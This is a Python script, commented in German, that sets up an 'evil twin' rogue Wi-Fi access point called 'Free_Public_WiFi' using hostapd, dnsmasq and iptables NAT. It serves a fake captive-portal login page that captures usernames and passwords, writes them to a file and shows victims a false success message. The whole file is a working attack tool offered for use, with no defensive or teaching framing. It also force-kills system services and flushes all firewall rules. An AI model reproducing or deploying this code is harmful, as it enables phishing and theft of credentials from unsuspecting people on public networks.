#!/usr/bin/env python3
import os
import sys
import time
import signal
import logging
import subprocess
from concurrent.futures import ThreadPoolExecutor
from http.server import HTTPServer, BaseHTTPRequestHandler
from contextlib import contextmanager

# Konfiguration
CONFIG = {
    "interface": "wlan0",
    "ssid": "Free_Public_WiFi",
    "channel": 6,
    "dhcp_range": "192.168.1.100,192.168.1.200,255.255.255.0,12h",
    "gateway": "192.168.1.1",
    "credentials_file": "/tmp/credentials.txt",
    "port": 8080  # Fallback wenn 80 belegt
}

# Logging einrichten
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('/tmp/evil_twin.log'),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

class EvilTwinHandler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        logger.info("%s - %s" % (self.address_string(), format%args))

    def do_GET(self):
        if self.path == "/login":
            self.send_login_page()
        else:
            self.redirect_to_login()

    def do_POST(self):
        if self.path == "/submit":
            self.handle_credentials()
        else:
            self.redirect_to_login()

    def send_login_page(self):
        self.send_response(200)
        self.send_header("Content-type", "text/html")
        self.end_headers()
        self.wfile.write(f"""
            <!DOCTYPE html>
            <html>
            <head><title>{CONFIG['ssid']} Login</title></head>
            <body>
                <h1>Network Login Required</h1>
                <form method="POST" action="/submit">
                    <input type="text" name="username" placeholder="Username" required><br>
                    <input type="password" name="password" placeholder="Password" required><br>
                    <button type="submit">Connect</button>
                </form>
            </body>
            </html>
        """.encode())

    def redirect_to_login(self):
        self.send_response(302)
        self.send_header("Location", "/login")
        self.end_headers()

    def handle_credentials(self):
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length).decode()
        logger.info(f"Captured credentials: {post_data}")

        with open(CONFIG['credentials_file'], 'a') as f:
            f.write(f"{time.ctime()} - {post_data}\n")

        self.send_response(200)
        self.send_header("Content-type", "text/html")
        self.end_headers()
        self.wfile.write(b"""
            <html><body>
            <h1>Login Successful!</h1>
            <p>You are now connected to the internet.</p>
            </body></html>
        """)

@contextmanager
def managed_process(cmd, cleanup_cmd=None):
    """Context Manager für Prozessverwaltung"""
    try:
        proc = subprocess.Popen(cmd, shell=True)
        yield proc
    finally:
        if cleanup_cmd:
            subprocess.run(cleanup_cmd, shell=True)
        if proc:
            proc.terminate()
            proc.wait()

class EvilTwin:
    def __init__(self):
        self.running = False
        self.server = None
        self.executor = ThreadPoolExecutor(max_workers=4)
        signal.signal(signal.SIGINT, self.cleanup)
        signal.signal(signal.SIGTERM, self.cleanup)

    def setup_network(self):
        """Netzwerkinterface konfigurieren"""
        cmds = [
            f"sudo ip addr flush dev {CONFIG['interface']}",
            f"sudo ip addr add {CONFIG['gateway']}/24 dev {CONFIG['interface']}",
            f"sudo ip link set {CONFIG['interface']} up"
        ]
        for cmd in cmds:
            subprocess.run(cmd, shell=True, check=True)

    def generate_configs(self):
        """Korrekt formatierte Konfigurationsdateien erstellen"""
        # hostapd.conf
        with open('/tmp/hostapd.conf', 'w') as f:
            f.write(f"""interface={CONFIG['interface']}
driver=nl80211
ssid={CONFIG['ssid']}
hw_mode=g
channel={CONFIG['channel']}
macaddr_acl=0
ignore_broadcast_ssid=0
""")

        # dnsmasq.conf
        with open('/tmp/dnsmasq.conf', 'w') as f:
            f.write(f"""interface={CONFIG['interface']}
dhcp-range={CONFIG['dhcp_range']}
dhcp-option=3,{CONFIG['gateway']}
dhcp-option=6,{CONFIG['gateway']}
server=8.8.8.8
log-queries
log-dhcp
no-resolv
""")

    def stop_conflicting_services(self):
        """Konfligierende Dienste stoppen"""
        services = ['hostapd', 'dnsmasq', 'apache2', 'nginx', 'lighttpd']
        for service in services:
            subprocess.run(f"sudo systemctl stop {service} 2>/dev/null", shell=True)
            subprocess.run(f"sudo pkill -9 {service} 2>/dev/null", shell=True)

        # WLAN Prozesse killen
        subprocess.run("sudo pkill -9 wpa_supplicant 2>/dev/null", shell=True)
        subprocess.run("sudo pkill -9 dhclient 2>/dev/null", shell=True)

    def start_services(self):
        """Alle benötigten Dienste starten"""
        self.stop_conflicting_services()
        self.setup_network()
        self.generate_configs()

        # HostAPD im Hintergrund starten
        self.executor.submit(
            subprocess.run,
            "sudo hostapd -B /tmp/hostapd.conf",
            shell=True, check=True
        )

        # DNSMasq im Hintergrund starten
        self.executor.submit(
            subprocess.run,
            "sudo dnsmasq -C /tmp/dnsmasq.conf",
            shell=True, check=True
        )

        # IP Forwarding aktivieren
        subprocess.run("sudo sysctl net.ipv4.ip_forward=1", shell=True)
        subprocess.run(f"sudo iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE", shell=True)
        subprocess.run(f"sudo iptables -A FORWARD -i {CONFIG['interface']} -o eth0 -j ACCEPT", shell=True)

    def start_web_server(self):
        """Webserver für Captive Portal starten"""
        try:
            self.server = HTTPServer(
                (CONFIG['gateway'], 80),
                EvilTwinHandler
            )
            logger.info(f"Web server running on http://{CONFIG['gateway']}:80")
        except OSError:
            self.server = HTTPServer(
                (CONFIG['gateway'], CONFIG['port']),
                EvilTwinHandler
            )
            logger.info(f"Web server running on http://{CONFIG['gateway']}:{CONFIG['port']}")

        self.running = True
        while self.running:
            self.server.handle_request()

    def cleanup(self, signum=None, frame=None):
        """Aufräumen bei Beendigung"""
        self.running = False
        logger.info("Shutting down Evil Twin...")

        if self.server:
            self.server.server_close()

        self.executor.shutdown(wait=False)
        self.stop_conflicting_services()

        # Netzwerkeinstellungen zurücksetzen
        subprocess.run(
            f"sudo ip addr flush dev {CONFIG['interface']}",
            shell=True
        )

        # IP Forwarding zurücksetzen
        subprocess.run("sudo sysctl net.ipv4.ip_forward=0", shell=True)
        subprocess.run("sudo iptables -F", shell=True)
        subprocess.run("sudo iptables -t nat -F", shell=True)

        logger.info(f"Captured credentials saved to {CONFIG['credentials_file']}")
        sys.exit(0)

    def run(self):
        """Hauptfunktion"""
        try:
            logger.info(f"Starting Evil Twin '{CONFIG['ssid']}' on {CONFIG['interface']}")
            self.start_services()
            self.start_web_server()
        except Exception as e:
            logger.error(f"Error: {str(e)}")
            self.cleanup()

if __name__ == "__main__":
    if os.geteuid() != 0:
        logger.error("This script must be run as root")
        sys.exit(1)

    evil_twin = EvilTwin()
    evil_twin.run()
